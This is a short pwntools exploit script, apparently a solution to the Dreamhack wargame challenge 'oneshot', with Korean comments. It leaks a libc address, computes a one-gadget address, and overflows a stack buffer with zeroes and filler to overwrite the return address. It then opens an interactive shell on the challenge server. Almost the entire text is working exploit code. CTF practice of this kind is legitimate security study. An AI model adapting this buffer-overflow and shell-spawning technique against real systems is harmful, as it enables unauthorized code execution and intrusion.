from pwn import *

#p = process("./oneshot")
p = remote("host8.dreamhack.games", 17915)
e = ELF("./oneshot")
libc = ELF("libc.so.6")

p.recvuntil(b"stdout: ")
stdout = int(p.recvline(), 16)

libc_base = stdout - libc.symbols["_IO_2_1_stdout_"]
og = [0x45216, 0x4526a, 0xf02a4, 0xf1147]
og = og[0] + libc_base

print(hex(libc_base))

# msg(16) + 패딩(8) + check(8)을 모두 0으로 채워, exit(0)을 우회했다.
payload = b"\x00" * 0x20 
# SFP 영역을 더미 값으로 덮는다
payload += b"A" * 8
# RET 자리에 One-gadget 주소를 넣는다.
payload += p64(og)[:8]

p.sendafter(b"MSG: ", payload)
p.recvline()

p.interactive()
